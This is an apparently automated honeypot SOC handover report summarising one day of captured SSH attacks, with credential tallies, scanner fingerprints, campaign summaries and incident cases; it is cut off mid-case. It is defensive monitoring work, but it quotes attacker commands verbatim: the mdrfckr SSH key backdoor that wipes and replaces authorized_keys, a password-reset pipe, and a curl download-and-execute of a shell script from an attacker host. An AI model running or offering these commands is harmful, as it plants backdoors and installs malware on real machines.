# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-04 |
| **Generated At** | 2026-12-04T20:13:32Z |
| **Shift Time** | 20:13 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **154** |
| Confirmed Threats | **115** |
| False Positives Filtered | **39** (25.3%) |
| Unique Attacker IPs | **93** |
| Countries of Origin | **27** |
| High Severity Cases | **63** |
| Medium Severity Cases | **1** |
| Low Severity Cases | **90** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **3213** |
| Unique Credential Pairs | **1478** |
| Unique Usernames | **536** |
| Unique Passwords | **1027** |
| Successful Auth Pairs | **3126** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 1126 |
| `admin` | 95 |
| `ubuntu` | 89 |
| `user` | 67 |
| `deploy` | 52 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 178 |
| `123` | 88 |
| `1234` | 70 |
| `1` | 43 |
| `root` | 43 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `support` | `support` | 14 |
| `sshd` | `admin` | 12 |
| `telecomadmin` | `admintelecom` | 12 |
| `root` | `abcd1234` | 10 |
| `admin` | `admin` | 9 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `user` | `user` | `77.239.124.150` | 2026-12-04T10:55:09 |
| `devops` | `12345` | `77.239.124.150` | 2026-12-04T10:55:16 |
| `claude` | `123` | `77.239.124.150` | 2026-12-04T10:55:22 |
| `amine` | `amine` | `77.239.124.150` | 2026-12-04T10:55:27 |
| `root` | `koolshare` | `77.239.124.150` | 2026-12-04T10:55:32 |
| `user10` | `user10` | `77.239.124.150` | 2026-12-04T10:55:37 |
| `deployer` | `1234567890` | `77.239.124.150` | 2026-12-04T10:55:43 |
| `root` | `170481` | `77.239.124.150` | 2026-12-04T10:55:48 |
| `root` | `qwer` | `77.239.124.150` | 2026-12-04T10:55:54 |
| `zq` | `zqzq` | `77.239.124.150` | 2026-12-04T10:55:59 |
| `admin1` | `modzmodz` | `77.239.124.150` | 2026-12-04T10:56:05 |
| `ec2-user` | `123456` | `77.239.124.150` | 2026-12-04T10:56:10 |
| `root` | `P@ssword1` | `77.239.124.150` | 2026-12-04T10:56:15 |
| `root` | `q` | `77.239.124.150` | 2026-12-04T10:56:21 |
| `root` | `utnubu` | `77.239.124.150` | 2026-12-04T10:56:27 |
| `administrator` | `12345678` | `77.239.124.150` | 2026-12-04T10:56:33 |
| `milad` | `milad` | `77.239.124.150` | 2026-12-04T10:56:38 |
| `root` | `adminpassword` | `10.0.0.73` | 2026-12-04T10:56:42 |
| `wangjing` | `wangjing` | `77.239.124.150` | 2026-12-04T10:56:44 |
| `root` | `12345` | `77.239.124.150` | 2026-12-04T10:56:49 |
_… 3106 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **154** |
| Sessions with Fingerprint | **16** |
| Unique HASSH Fingerprints | **16** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 45 |
| Paramiko (Python) | 9 |
| Unknown | 6 |
| libssh | 3 |
| OpenSSH | 1 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `7d01d047ace6...` | Mirai/variant | 12 | 4 |
| `16443846184e...` | Generic scanner | 11 | 5 |
| `0a07365cc01f...` | Generic scanner | 8 | 4 |
| `4c94058d5e9e...` | libssh-based | 7 | 1 |
| `eff4c24daffc...` | Modern SSH client | 4 | 1 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `7d01d047ace6...` | Go SSH scanner | 12 | 4 | Mirai/variant |
| `16443846184e...` | Go SSH scanner | 11 | 5 | Generic scanner |
| `0a07365cc01f...` | Go SSH scanner | 8 | 4 | Generic scanner |
| `4c94058d5e9e...` | Paramiko (Python) | 7 | 1 | libssh-based |
| `95420f9d932d...` | Unknown | 5 | 5 | — |
| `eff4c24daffc...` | Go SSH scanner | 4 | 1 | Modern SSH client |
| `e54ef3ec27fe...` | Go SSH scanner | 4 | 4 | Generic scanner |
| `f555226df196...` | libssh | 3 | 2 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **23** |
| Campaign Clusters | **3** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1083, T1082` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
cat /proc/cpuinfo | grep name | wc -l
```
```
echo -e "Admin@\nN9JsxKZ0cEND\nN9JsxKZ0cEND"|passwd|bash
```
```
Enter new UNIX password:
```
Source IPs: `120.48.9.221`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
echo SHELL_TEST
```
```
/bin/busybox TEST
```
```
cat /proc
```
```
./
```
Source IPs: `212.56.43.199`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `213.230.127.104`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **93** |
| Unique ASNs | **36** |
| High-Risk ASNs | **20** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 30 | HIGH |
| `AS14061` | DigitalOcean, LLC | 14 | HIGH |
| `AS213412` | ONYPHE SAS | 7 | LOW |
| `AS4766` | Korea Telecom | 4 | HIGH |
| `AS393406` | DigitalOcean, LLC | 3 | HIGH |
| `AS396982` | Google LLC | 3 | LOW |
| `AS198364` | BANATSYNC SRL | 2 | HIGH |
| `AS10439` | CariNet, Inc. | 2 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (58)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-7c985d95ebd2

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]150` |
| **First Seen** | 2026-12-04 10:55 |
| **Last Seen** | 2026-12-04 10:55 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 10:55:08` | `cowrie.session.connect` |
| `2026-12-04 10:55:08` | `cowrie.client.version` |
| `2026-12-04 10:55:08` | `cowrie.client.kex` |
| `2026-12-04 10:55:09` | `cowrie.login.success` |
| `2026-12-04 10:55:09` | `cowrie.session.params` |
| `2026-12-04 10:55:09` | `cowrie.command.input` |
| `2026-12-04 10:55:10` | `cowrie.log.closed` |
| `2026-12-04 10:55:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]150` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1699d3db83f6

| Field | Detail |
|---|---|
| **Source IP** | `172.236.228[.]220` |
| **First Seen** | 2026-12-04 11:06 |
| **Last Seen** | 2026-12-04 11:06 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 13_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/108.0.0[.]0 Safari/537.36, Accept: */*, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:06:48` | `cowrie.session.connect` |
| `2026-12-04 11:06:48` | `cowrie.login.success` |
| `2026-12-04 11:06:49` | `cowrie.session.params` |
| `2026-12-04 11:06:49` | `cowrie.command.input` |
| `2026-12-04 11:06:49` | `cowrie.command.input` |
| `2026-12-04 11:06:49` | `cowrie.command.failed` |
| `2026-12-04 11:06:49` | `cowrie.command.input` |
| `2026-12-04 11:06:49` | `cowrie.command.failed` |
| `2026-12-04 11:06:49` | `cowrie.command.input` |
| `2026-12-04 11:06:49` | `cowrie.log.closed` |
| `2026-12-04 11:06:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.236.228[.]220` to AbuseIPDB if not already reported
- [ ] Block `172.236.228[.]220` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4413225ef80d

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-04 11:16 |
| **Last Seen** | 2026-12-04 11:16 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:16:03` | `cowrie.session.connect` |
| `2026-12-04 11:16:03` | `cowrie.client.version` |
| `2026-12-04 11:16:03` | `cowrie.client.kex` |
| `2026-12-04 11:16:04` | `cowrie.login.success` |
| `2026-12-04 11:16:04` | `cowrie.direct-tcpip.request` |
| `2026-12-04 11:16:04` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 11:16:04` | `cowrie.direct-tcpip.data` |
| `2026-12-04 11:16:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4297c3bf17f6

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]234` |
| **First Seen** | 2026-12-04 11:16 |
| **Last Seen** | 2026-12-04 11:16 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:16:09` | `cowrie.session.connect` |
| `2026-12-04 11:16:09` | `cowrie.client.version` |
| `2026-12-04 11:16:09` | `cowrie.client.kex` |
| `2026-12-04 11:16:09` | `cowrie.login.success` |
| `2026-12-04 11:16:09` | `cowrie.direct-tcpip.request` |
| `2026-12-04 11:16:09` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 11:16:09` | `cowrie.direct-tcpip.data` |
| `2026-12-04 11:16:09` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]234` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]234` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9fe5ad303414

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-04 11:17 |
| **Last Seen** | 2026-12-04 11:17 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:17:16` | `cowrie.session.connect` |
| `2026-12-04 11:17:16` | `cowrie.client.version` |
| `2026-12-04 11:17:16` | `cowrie.client.kex` |
| `2026-12-04 11:17:16` | `cowrie.login.success` |
| `2026-12-04 11:17:17` | `cowrie.direct-tcpip.request` |
| `2026-12-04 11:17:17` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 11:17:17` | `cowrie.direct-tcpip.data` |
| `2026-12-04 11:17:17` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-621c79a4ac11

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-04 11:18 |
| **Last Seen** | 2026-12-04 11:18 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:18:34` | `cowrie.session.connect` |
| `2026-12-04 11:18:34` | `cowrie.client.version` |
| `2026-12-04 11:18:34` | `cowrie.client.kex` |
| `2026-12-04 11:18:35` | `cowrie.login.success` |
| `2026-12-04 11:18:35` | `cowrie.direct-tcpip.request` |
| `2026-12-04 11:18:35` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 11:18:35` | `cowrie.direct-tcpip.data` |
| `2026-12-04 11:18:35` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2fd299368ec4

| Field | Detail |
|---|---|
| **Source IP** | `103.133.36[.]2` |
| **First Seen** | 2026-12-04 11:23 |
| **Last Seen** | 2026-12-04 11:23 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo "$(uname -a) -$(cat /proc/cpuinfo | grep 'name' | cut -f2 -d: | uniq -c | sed 's/  */ /g')", uname -a, cat /proc/cpuinfo | grep name | cut -f2 -d: | uniq -c | sed s/  */ /g` |
| **TTPs (MITRE)** | T1078 · T1083 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:23:55` | `cowrie.session.connect` |
| `2026-12-04 11:23:55` | `cowrie.client.version` |
| `2026-12-04 11:23:55` | `cowrie.client.kex` |
| `2026-12-04 11:23:57` | `cowrie.login.success` |
| `2026-12-04 11:23:58` | `cowrie.session.params` |
| `2026-12-04 11:23:58` | `cowrie.command.input` |
| `2026-12-04 11:23:58` | `cowrie.command.input` |
| `2026-12-04 11:23:58` | `cowrie.command.input` |
| `2026-12-04 11:23:58` | `cowrie.log.closed` |
| `2026-12-04 11:23:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `103.133.36[.]2` to AbuseIPDB if not already reported
- [ ] Block `103.133.36[.]2` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5599a3cad4ee

| Field | Detail |
|---|---|
| **Source IP** | `109.160.32[.]134` |
| **First Seen** | 2026-12-04 11:38 |
| **Last Seen** | 2026-12-04 11:38 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:38:08` | `cowrie.session.connect` |
| `2026-12-04 11:38:08` | `cowrie.client.version` |
| `2026-12-04 11:38:08` | `cowrie.client.kex` |
| `2026-12-04 11:38:09` | `cowrie.login.success` |
| `2026-12-04 11:38:10` | `cowrie.session.params` |
| `2026-12-04 11:38:10` | `cowrie.command.input` |
| `2026-12-04 11:38:10` | `cowrie.log.closed` |
| `2026-12-04 11:38:10` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `109.160.32[.]134` to AbuseIPDB if not already reported
- [ ] Block `109.160.32[.]134` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-158b9b402793

| Field | Detail |
|---|---|
| **Source IP** | `120.48.9[.]221` |
| **First Seen** | 2026-12-04 11:50 |
| **Last Seen** | 2026-12-04 11:51 |
| **Session Duration** | 76s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, cat /proc/cpuinfo | grep name | wc -l, echo -e "Admin@\nN9JsxKZ0cEND\nN9JsxKZ0cEND"|passwd|bash, Enter new UNIX password: ` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1053.003 · T1057 · T1059.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 11:50:14` | `cowrie.session.connect` |
| `2026-12-04 11:50:14` | `cowrie.client.version` |
| `2026-12-04 11:50:14` | `cowrie.client.kex` |
| `2026-12-04 11:50:15` | `cowrie.login.success` |
| `2026-12-04 11:50:17` | `cowrie.session.params` |
| `2026-12-04 11:50:17` | `cowrie.command.input` |
| `2026-12-04 11:50:17` | `cowrie.command.failed` |
| `2026-12-04 11:50:17` | `cowrie.log.closed` |
| `2026-12-04 11:50:18` | `cowrie.session.params` |
| `2026-12-04 11:50:18` | `cowrie.command.input` |
| `2026-12-04 11:50:20` | `cowrie.session.file_download` |
| `2026-12-04 11:50:20` | `cowrie.log.closed` |
| `2026-12-04 11:50:41` | `cowrie.session.params` |
| `2026-12-04 11:50:41` | `cowrie.command.input` |
| `2026-12-04 11:50:43` | `cowrie.log.closed` |
| … | _49 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `120.48.9[.]221` to AbuseIPDB if not already reported
- [ ] Block `120.48.9[.]221` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c418c3ad9fb0

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]150` |
| **First Seen** | 2026-12-04 12:00 |
| **Last Seen** | 2026-12-04 12:00 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:00:03` | `cowrie.session.connect` |
| `2026-12-04 12:00:03` | `cowrie.client.version` |
| `2026-12-04 12:00:03` | `cowrie.client.kex` |
| `2026-12-04 12:00:03` | `cowrie.login.success` |
| `2026-12-04 12:00:04` | `cowrie.session.params` |
| `2026-12-04 12:00:04` | `cowrie.command.input` |
| `2026-12-04 12:00:04` | `cowrie.log.closed` |
| `2026-12-04 12:00:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]150` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]150` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-34651c159fb9

| Field | Detail |
|---|---|
| **Source IP** | `109.160.32[.]134` |
| **First Seen** | 2026-12-04 12:00 |
| **Last Seen** | 2026-12-04 12:00 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:00:04` | `cowrie.session.connect` |
| `2026-12-04 12:00:04` | `cowrie.client.version` |
| `2026-12-04 12:00:04` | `cowrie.client.kex` |
| `2026-12-04 12:00:05` | `cowrie.login.success` |
| `2026-12-04 12:00:06` | `cowrie.session.params` |
| `2026-12-04 12:00:06` | `cowrie.command.input` |
| `2026-12-04 12:00:06` | `cowrie.log.closed` |
| `2026-12-04 12:00:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `109.160.32[.]134` to AbuseIPDB if not already reported
- [ ] Block `109.160.32[.]134` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1ed5b9fbaeba

| Field | Detail |
|---|---|
| **Source IP** | `78.128.112[.]74` |
| **First Seen** | 2026-12-04 12:01 |
| **Last Seen** | 2026-12-04 12:01 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo 'SSH check'` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:01:39` | `cowrie.session.connect` |
| `2026-12-04 12:01:39` | `cowrie.client.version` |
| `2026-12-04 12:01:39` | `cowrie.client.kex` |
| `2026-12-04 12:01:40` | `cowrie.login.success` |
| `2026-12-04 12:01:41` | `cowrie.session.params` |
| `2026-12-04 12:01:41` | `cowrie.command.input` |
| `2026-12-04 12:01:41` | `cowrie.log.closed` |
| `2026-12-04 12:01:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `78.128.112[.]74` to AbuseIPDB if not already reported
- [ ] Block `78.128.112[.]74` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-70f2760535c4

| Field | Detail |
|---|---|
| **Source IP** | `45.198.224[.]192` |
| **First Seen** | 2026-12-04 12:04 |
| **Last Seen** | 2026-12-04 12:05 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo QZ9$((3+4)), (3+4` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:04:56` | `cowrie.session.connect` |
| `2026-12-04 12:04:56` | `cowrie.login.success` |
| `2026-12-04 12:04:57` | `cowrie.session.params` |
| `2026-12-04 12:04:57` | `cowrie.command.input` |
| `2026-12-04 12:04:57` | `cowrie.command.input` |
| `2026-12-04 12:05:04` | `cowrie.log.closed` |
| `2026-12-04 12:05:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `45.198.224[.]192` to AbuseIPDB if not already reported
- [ ] Block `45.198.224[.]192` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cd6c2171377e

| Field | Detail |
|---|---|
| **Source IP** | `196.251.102[.]210` |
| **First Seen** | 2026-12-04 12:11 |
| **Last Seen** | 2026-12-04 12:11 |
| **Session Duration** | 5s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `curl -O hxxp://196.251.102[.]210/nano.sh ; chmod 777 nano.sh ; ./nano.sh` |
| **Download Attempts** | hxxp://196.251.102[.]210/nano.sh |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:11:29` | `cowrie.session.connect` |
| `2026-12-04 12:11:29` | `cowrie.client.version` |
| `2026-12-04 12:11:29` | `cowrie.client.kex` |
| `2026-12-04 12:11:29` | `cowrie.login.success` |
| `2026-12-04 12:11:30` | `cowrie.session.params` |
| `2026-12-04 12:11:30` | `cowrie.command.input` |
| `2026-12-04 12:11:33` | `cowrie.session.file_download` |
| `2026-12-04 12:11:33` | `cowrie.session.file_download.failed` |
| `2026-12-04 12:11:34` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `196.251.102[.]210` to AbuseIPDB if not already reported
- [ ] Block `196.251.102[.]210` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dfe24487e5cd

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]204` |
| **First Seen** | 2026-12-04 12:22 |
| **Last Seen** | 2026-12-04 12:23 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:22:30` | `cowrie.session.connect` |
| `2026-12-04 12:22:30` | `cowrie.telnet.option` |
| `2026-12-04 12:22:30` | `cowrie.telnet.option` |
| `2026-12-04 12:23:03` | `cowrie.login.success` |
| `2026-12-04 12:23:03` | `cowrie.session.params` |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]204` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]204` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a876bf586e18

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-04 12:32 |
| **Last Seen** | 2026-12-04 12:32 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 12:32:38` | `cowrie.session.connect` |
| `2026-12-04 12:32:38` | `cowrie.client.version` |
| `2026-12-04 12:32:38` | `cowrie.client.kex` |
